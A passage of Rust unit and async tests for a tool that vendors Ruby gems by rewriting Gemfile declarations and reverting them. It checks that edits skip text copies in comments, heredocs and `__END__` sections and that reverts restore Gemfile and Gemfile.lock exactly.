                            assert_eq!(wired, format!("{text}{block}"), "{what} {nl:?}");
                        }
                        other => panic!("{what} {nl:?}: {other:?}"),
                    }
                }
            }
        }

        /// The same line once as text and once as code: the code line is
        /// the declaration, and the edit lands on it, wherever the text
        /// copy sits.
        #[test]
        fn the_edit_lands_on_the_code_line_not_its_text_twin() {
            for (what, twin) in text_twins() {
                for nl in ["\n", "\r\n"] {
                    let head = "source \"https://rubygems.org\"\n\n";
                    // The data section ends the code, so its twin goes last.
                    let text = if what == "data section" {
                        format!("{head}{RACK}\n{twin}")
                    } else {
                        format!("{head}{twin}{RACK}\n")
                    }
                    .replace('\n', nl);
                    let plan = plan_gemfile_edit(&text, "rack", "3.2.6", "p")
                        .unwrap_or_else(|why| panic!("{what} {nl:?}: {why}"));
                    assert!(
                        matches!(plan, GemfilePlan::Rewrite { .. }),
                        "{what} {nl:?}: {plan:?}"
                    );
                    let wired = apply_gemfile_plan(&text, &plan);
                    let new = "gem \"rack\", \"3.2.6\", path: \"p\"";
                    let want = if what == "data section" {
                        format!("{head}{new}\n{twin}")
                    } else {
                        format!("{head}{twin}{new}\n")
                    }
                    .replace('\n', nl);
                    assert_eq!(wired, want, "{what} {nl:?}");
                }
            }
        }

        /// A stray quote on a line above does not hide the declaration: the
        /// reader carries no string from one line to the next.
        #[test]
        fn a_quote_left_open_on_a_line_hides_no_declaration() {
            for above in [
                "puts %(Don't forget bin/setup)",
                "warn %q(it's)",
                "puts %w[a' b]",
                "x = 6 / 2 # it's half",
            ] {
                let text = format!("source \"https://rubygems.org\"\n{above}\n{RACK}\n");
                let plan = plan_gemfile_edit(&text, "rack", "3.2.6", "p")
                    .unwrap_or_else(|why| panic!("{above}: {why}"));
                assert_eq!(
                    apply_gemfile_plan(&text, &plan),
                    text.replace(RACK, "gem \"rack\", \"3.2.6\", path: \"p\""),
                    "{above}"
                );
                // Nor the end of the file, where the managed block goes.
                assert!(
                    matches!(
                        plan_gemfile_edit(&text, "base64", "0.2.0", "p"),
                        Ok(GemfilePlan::Append { .. })
                    ),
                    "{above}"
                );
            }
        }

        /// A release before #2582 wired the line where it stood as text
        /// and gave the lock the `PATH` section. The revert still undoes
        /// that pair. With a declaration of the gem in code beside it,
        /// the text is the user's and stays.
        #[tokio::test]
        async fn revert_undoes_a_line_an_older_release_wired_as_text() {
            let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
            let (result, entry, _) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{:?}", result.error);
            let entry = entry.unwrap();
            let wired_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
            let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            let wired_lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();

            // The text copy beside a declaration in code is not touched.
            let beside = wired.replace(
                &wired_line,
                &format!("=begin\n{wired_line}\n=end\ngem \"rack\", \"3.2.7\""),
            );
            tokio::fs::write(root.join(GEMFILE), &beside).await.unwrap();
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert!(outcome.drift_skipped(), "{:?}", outcome.warnings);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                beside
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                wired_lock
            );

            // What the older release left: the wired line is text.
            let as_text = wired.replace(&wired_line, &format!("=begin\n{wired_line}\n=end"));
            tokio::fs::write(root.join(GEMFILE), &as_text)
                .await
                .unwrap();
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert!(!outcome.drift_skipped(), "{:?}", outcome.warnings);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                GEMFILE_DIRECT.replace(RACK, &format!("=begin\n{RACK}\n=end"))
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                LOCK_DIRECT
            );
        }

        /// A `<<` that opens no heredoc (a shovel call, one inside a `%w`
        /// literal or a regexp) reads as a heredoc that never ends. Ruby
        /// loads no file with one, so the reader does not believe it: the
        /// declaration below is still the one rewritten, and the managed
        /// block is still appended, as before #2582.
        #[test]
        fn a_heredoc_that_never_ends_hides_no_declaration() {
            for above in [
                "plugins <<extra",
                "NAMES = %w[a <<b c]",
                "ok = name =~ /<<x/",
                "=begin",
            ] {
                for nl in ["\n", "\r\n"] {
                    let text = format!("source \"https://rubygems.org\"\n{above}\n{RACK}\n")
                        .replace('\n', nl);
                    let plan = plan_gemfile_edit(&text, "rack", "3.2.6", "p")
                        .unwrap_or_else(|why| panic!("{above}: {why}"));
                    assert_eq!(
                        apply_gemfile_plan(&text, &plan),
                        text.replace(RACK, "gem \"rack\", \"3.2.6\", path: \"p\""),
                        "{above}"
                    );
                    assert!(
                        matches!(
                            plan_gemfile_edit(&text, "base64", "0.2.0", "p"),
                            Ok(GemfilePlan::Append { .. })
                        ),
                        "{above}"
                    );
                }
            }
            // One that ends is a heredoc, to its last line or the file's.
            for text in [
                format!("NOTE = <<TEXT\n{RACK}\nTEXT\n"),
                format!("NOTE = <<TEXT\n{RACK}\nTEXT"),
            ] {
                assert!(
                    matches!(
                        plan_gemfile_edit(&text, "rack", "3.2.6", "p"),
                        Ok(GemfilePlan::Append { .. })
                    ),
                    "{text:?}"
                );
            }
        }

        /// A source option on a line that is text does not make the gem one
        /// that picks its source.
        #[test]
        fn a_source_option_in_text_selects_no_source() {
            let text = "=begin\ngem \"rack\", git: \"https://example.test/rack.git\"\n=end\ngem \"rack\"\n";
            assert!(!declaration_selects_source(text, "rack"));
            let text = "gem \"rack\", git: \"https://example.test/rack.git\"\n";
            assert!(declaration_selects_source(text, "rack"));
        }

        /// Vendor and revert over a Gemfile that holds the declaration's
        /// line as text too: the code line is wired, the text stays, and
        /// the revert gives both files back byte for byte.
        #[tokio::test]
        async fn vendor_and_revert_leave_the_text_twin_alone() {
            for (what, twin) in text_twins() {
                let head = "source \"https://rubygems.org\"\n\ngem \"puma\"\n";
                let gemfile = if what == "data section" {
                    format!("{head}{RACK}\n{twin}")
                } else {
                    format!("{head}{twin}{RACK}\n")
                };
                let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
                let (result, entry, _) =
                    unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
                assert!(result.success, "{what}: {:?}", result.error);
                let new = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
                let want = if what == "data section" {
                    format!("{head}{new}\n{twin}")
                } else {
                    format!("{head}{twin}{new}\n")
                };
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    want,
                    "{what}"
                );

                let outcome = revert_gem(&entry.unwrap(), &root, false).await;
                assert!(outcome.success, "{what}: {:?}", outcome.error);
                assert!(!outcome.drift_skipped(), "{what}: {:?}", outcome.warnings);
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    gemfile,
                    "{what}"
                );
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                        .await
                        .unwrap(),
                    LOCK_DIRECT,
                    "{what}"
                );
            }
        }

        /// The managed block goes at the end of the Gemfile. Behind
        /// `__END__` it would declare nothing while the lock names the
        /// gem: refused before any write.
        #[tokio::test]
        async fn a_block_that_would_land_in_text_is_refused() {
            for tail in ["__END__\nnotes\n", "__END__", "__END__  \n\n"] {
                for nl in ["\n", "\r\n"] {
                    let gemfile = format!("{GEMFILE_TRANSITIVE}{tail}").replace('\n', nl);
                    let (_tmp, root, installed, blobs, record) =
                        fixture(&gemfile, LOCK_TRANSITIVE).await;
                    let (code, detail) =
                        unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
                    assert_eq!(code, GEMFILE_DECLARATION_NOT_EDITABLE, "{tail:?}");
                    assert!(
                        detail.contains("`__END__` data section")
                            && detail.contains("`--mode agent`"),
                        "{tail:?}: {detail}"
                    );
                    assert_eq!(
                        tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                        gemfile,
                        "{tail:?}"
                    );
                    assert_eq!(
                        tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                            .await
                            .unwrap(),
                        LOCK_TRANSITIVE,
                        "{tail:?}"
                    );
                    assert!(!root.join(".socket/vendor").exists(), "{tail:?}");
                }
            }
        }

        /// A gem that only text names is transitive: vendor appends the
        /// managed block and the revert removes it, also after the user
        /// edited the block's line.
        #[tokio::test]
        async fn a_gem_only_text_names_gets_the_managed_block() {
            for (what, twin) in text_twins() {
                // Behind `__END__` the block would be text: refused above.
                if what == "data section" {
                    continue;
                }
                let gemfile = format!("source \"https://rubygems.org\"\n\ngem \"puma\"\n{twin}");
                for edit_block in [false, true] {
                    let (_tmp, root, installed, blobs, record) =
                        fixture(&gemfile, LOCK_TRANSITIVE).await;
                    let (result, entry, _) =
                        unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
                    assert!(result.success, "{what}: {:?}", result.error);
                    let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
                    let line = format!(
                        "gem \"rack\", \"3.2.6\", path: \"{}\", require: false",
                        copy_rel()
                    );
                    assert_eq!(
                        wired,
                        format!("{gemfile}{MANAGED_OPEN}\n{line}\n{MANAGED_CLOSE}\n"),
                        "{what}"
                    );
                    if edit_block {
                        let edited = wired.replace(&line, &format!("{line}, group: :web"));
                        tokio::fs::write(root.join(GEMFILE), edited).await.unwrap();
                    }
                    let outcome = revert_gem(&entry.unwrap(), &root, false).await;
                    assert!(outcome.success, "{what}: {:?}", outcome.error);
                    assert!(
                        !outcome.drift_skipped(),
                        "{what} (edited: {edit_block}): {:?}",
                        outcome.warnings
                    );
                    assert_eq!(
                        tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                        gemfile,
                        "{what} (edited: {edit_block})"
                    );
                    assert_eq!(
                        tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                            .await
                            .unwrap(),
                        LOCK_TRANSITIVE,
                        "{what} (edited: {edit_block})"
                    );
                }
            }
        }

        /// The user edited the wired line of a Gemfile that also holds the
        /// declaration's line as text. The text is not a second
        /// declaration: the revert restores the line around the edit, as
        /// it does without the text (#2338).
        #[tokio::test]
        async fn revert_of_an_edited_wired_line_does_not_count_text() {
            for (what, twin) in text_twins() {
                let head = "source \"https://rubygems.org\"\n\ngem \"puma\"\n";
                let gemfile = if what == "data section" {
                    format!("{head}{RACK}\n{twin}")
                } else {
                    format!("{head}{twin}{RACK}\n")
                };
                let wired_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
                let (outcome, gemfile_after, lock_after) =
                    revert_after_gemfile_edit(&gemfile, LOCK_DIRECT, |wired| {
                        wired.replace(&wired_line, &format!("{wired_line}, require: false"))
                    })
                    .await;
                assert!(outcome.success, "{what}: {:?}", outcome.error);
                assert!(!outcome.drift_skipped(), "{what}: {:?}", outcome.warnings);
                let want = if what == "data section" {
                    format!("{head}{RACK}, require: false\n{twin}")
                } else {
                    format!("{head}{twin}{RACK}, require: false\n")
                };
                assert_eq!(gemfile_after, want, "{what}");
                assert_eq!(lock_after, LOCK_DIRECT, "{what}");
            }
        }

        /// The wired line was edited into a form the revert does not
        /// rewrite (the pin moved off the vendored version). The original
        /// line standing in text does not mean the Gemfile went back to
        /// it: that is drift, and the lock stays wired beside the Gemfile.
        #[tokio::test]
        async fn the_original_line_in_text_is_not_a_converged_gemfile() {
            for (what, twin) in text_twins() {
                let head = "source \"https://rubygems.org\"\n\ngem \"puma\"\n";
                let gemfile = if what == "data section" {
                    format!("{head}{RACK}\n{twin}")
                } else {
                    format!("{head}{twin}{RACK}\n")
                };
                let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
                let (result, entry, _) =
                    unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
                assert!(result.success, "{what}: {:?}", result.error);
                let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
                let drifted = wired.replace("\"3.2.6\", path:", "\"3.2.7\", path:");
                assert_ne!(drifted, wired, "{what}");
                tokio::fs::write(root.join(GEMFILE), &drifted)
                    .await
                    .unwrap();
                let wired_lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap();

                let outcome = revert_gem(&entry.unwrap(), &root, false).await;
                assert!(outcome.success, "{what}: {:?}", outcome.error);
                assert!(outcome.drift_skipped(), "{what}: {:?}", outcome.warnings);
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    drifted,
                    "{what}"
                );
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                        .await
                        .unwrap(),
                    wired_lock,
                    "{what}: the lock stays wired"
                );
            }
        }
    }
}
